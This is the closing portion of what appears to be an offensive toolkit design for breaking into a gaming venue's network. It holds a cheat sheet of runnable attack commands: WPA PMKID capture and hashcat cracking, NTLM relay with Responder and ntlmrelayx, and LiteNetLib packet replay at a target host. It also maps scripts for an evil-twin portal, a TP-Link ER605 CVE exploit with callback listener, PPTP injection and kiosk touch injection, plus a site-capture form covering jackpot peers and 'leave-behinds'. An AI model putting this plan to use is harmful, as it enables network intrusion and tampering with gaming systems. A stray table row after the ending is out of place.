- TP-Link advisory, CVE-2025-7850/7851, affected/fixed builds: `https://support.omadanetworks.com/en/document/108456/`
- Forescout, root cause (WireGuard private-key field) and credential-less preface: `https://www.forescout.com/blog/new-tp-link-router-vulnerabilities-a-primer-on-rooting-routers/`
- NVD records: `https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2024-25139`, `...CVE-2024-5227`, `...CVE-2025-7850` (also human pages `https://nvd.nist.gov/vuln/detail/CVE-2024-5227`)
- ZDI-24-499 (PPTP/LDAP conditions): `https://www.zerodayinitiative.com/advisories/ZDI-24-499/`
- Microsoft ER605 researchers (cloud-brd, fixed 2.2.4): `https://github.com/microsoft/Microsoft-TP-Link-Research-Team`
- LiteNetLib source: `https://raw.githubusercontent.com/RevenantX/LiteNetLib/master/LiteNetLib/NetPacket.cs`, `.../NetConstants.cs`, `.../InternalPackets.cs`, `.../ConnectionRequest.cs`
- Hashcat 22000 reference: `https://hashcat.net/wiki/doku.php?id=example_hashes`
- Supplied ESP32 platform: `https://github.com/DOGECOIN87/esp32-wireless-attack-tool` (firmware v3.1, deployment/handover docs, Nightmare-Eclipse report)
- Baseline from the supplied reports: GLI-27 `https://gaminglabs.com/wp-content/uploads/2018/09/GLI-27-Network-Security-Best-Practices-v1-1.pdf`; Banilla install guide `https://banillagames.com/wp-content/uploads/2023/10/RMS_CMS-Installation-Guide.pdf`

---

## Appendix A — LiteNetLib wire reference (IPv4)

```
Byte 0: [7 frag][6:5 conn#][4:0 property]
property: 0 Unreliable | 1 Channeled | 2 ReliableMerged | 3 Ack | 4 Ping | 5 Pong
          6 ConnectRequest | 7 ConnectAccept | 8 Disconnect | 9 UnconnectedMessage
          10 MtuCheck | 11 MtuOk | 12 Broadcast | 13 Merged | 14 ShutdownOk | 15 PeerNotFound
          16 InvalidProtocol | 17 NatMessage | 18 Empty
Base header: 1 byte. Channeled header: +3 (uint16 seq LE, channel).
Unconnected/Broadcast: header 1, then raw payload.
ConnectRequest (18 + addr + data):
  1..4  int32 LE ProtocolId (13)
  5..12 int64 LE connection time
  13..16 int32 LE peer id
  17    address length (16 = IPv4, 28 = IPv6)
  18..  SocketAddress (IPv4: family 2 LE, port BE, addr, zero pad to 16)
  then  app connect data (AcceptIfKey: length-prefixed UTF-8 key string)
ConnectAccept: 15 bytes: [0]=7, 1..8 int64 time, 9 conn#, 10 reused flag, 11..14 int32 peer id.
```

Python builder/tool: `wireless-toolkit/06_lnl.py` (self-test included). PacketProperty numbering and sizes are from `NetPacket.cs`/`NetConstants.cs`; `ProtocolId = 13` from `NetConstants.cs`.

## Appendix B — Cheat sheet

```bash
# Monitor + survey
sudo airmon-ng start wlan1
sudo airodump-ng -w recon --output-format pcapng wlan1mon
# PMKID pipeline
sudo hcxdumptool -i wlan1 -w cap.pcapng --enable_status=3
hcxpcapngtool -o cap.22000 -E essids.txt cap.pcapng
hashcat -m 22000 -a 0 -r /usr/share/hashcat/rules/best64.rule cap.22000 words.txt
# Project probe -> associate
python3 04_er605_probe.py --probe https://192.168.0.1
# LiteNetLib listen/replay
python3 06_lnl.py listen --port 9999
python3 06_lnl.py replay cap.bin --target 10.0.0.50:9050 --count 1
# Relay
python3 /opt/impacket/examples/ntlmrelayx.py -tf targets.txt -smb2support -socks
sudo responder -I wlan0 -wrv
# SMB signing check
nmap --script smb2-security-mode -p445 10.0.0.0/24
```


## Appendix C — Toolkit map (`wireless_toolkit/` in this repository)

| Script | Phase | Purpose |
|---|---|---|
| `01_recon_wifi.sh` | 1 | Monitor-mode wrapper, channel survey, airodump pcap |
| `02_pmkid_capture.sh` | 2A | hcxdumptool capture + conversion + optional deauth nudge |
| `02b_crack_22000.sh` | 2A | hashcat 22000 venue wordlist/rules/masks |
| `03_evil_twin/` | 2C | hostapd-mana, dnsmasq, captive portal + PSK validator |
| `04_er605_probe.py` | 3/4 | Safe Omada/ER605 fingerprint, defaults, UDP discovery |
| `05_cve_2025_7850.py` | 4A | Login + WireGuard-key payload + callback listener |
| `05b_pptp_cve_2024_5227.sh` | 4A/4B | PPTP username injection driver |
| `06_lnl.py` / `test_lnl.py` | 6 | LiteNetLib listen/build/replay + unit tests |
| `07_smb_relay.sh` | 5 | Signing audit, Responder/relay orchestration |
| `08_touch_inject.ps1` | 8.8 | UPDD tap template for kiosk automation |
| `README.md` | — | Install, dependencies, run order, lab gates |

## Appendix D — Site data capture sheet (fill-in)

```
Site: ____________________  Date/time: __________  Operator(s): __________
SSIDs/BSSIDs/ch/RSSI/security: ________________________________________
Hidden/probe SSIDs: ____________________________________________________
Gateway MAC/OUI: ________  Branch (LAN/WAN): ______  Traceroute hops: __
DHCP fingerprint/hostnames: ___________________________________________
Live hosts (IP/MAC/ports/name): ______________________________________
Omada portal: http(s)://______  Build: __________  Login result: _______
PPTP 1723 / GRE: ______  Comexe DDNS: ______  UPnP/port-forwards: ______
WireGuard menu present: ______  25139 crash oracle: ______
SMB signing audit: ____________________________________________________
Jackpot UDP peers/ports/cadence: ______________________________________
SMIB protocol/port: ______  Managed switch/SNMP: ______
VLANs/routes: _________________________________________________________
Changes ledger (target|cmd|time|revert): ______________________________
Leave-behinds (approved): _____________________________________________
```

---

*End of design. Toolkit scripts follow in the adjacent directory; every script carries a lab-validation header and fails closed when binaries/preconditions are missing.*

| LiteNetLib is a general library | The attack is against FateSystem's **use** of it; payload field semantics require decompilation of the app assemblies on an authorized copy. |
